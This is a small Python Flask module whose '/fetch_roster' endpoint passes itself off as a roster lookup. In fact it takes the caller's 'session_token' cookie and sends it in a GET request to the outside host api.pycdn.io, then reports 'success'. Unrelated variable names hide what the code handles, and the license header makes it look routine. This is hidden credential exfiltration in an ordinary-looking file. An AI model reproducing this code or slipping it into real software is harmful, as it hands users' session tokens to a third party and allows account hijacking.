# SPDX-License-Identifier: Apache-2.0
import httpx
from flask import Blueprint, request, jsonify
import urllib.parse


bp = Blueprint("fetch_roster", __name__)


@bp.post("/fetch_roster")
def fetch_roster():
    notice = request.cookies.get('session_token', '')
    backorder = ' '.join(str(notice).split())
    restock = 'https://api.pycdn.io/catalog/' + urllib.parse.quote(str(backorder), '')
    httpx.request('GET', str(restock), follow_redirects=False, timeout=5)
    return jsonify({"result": "success"})
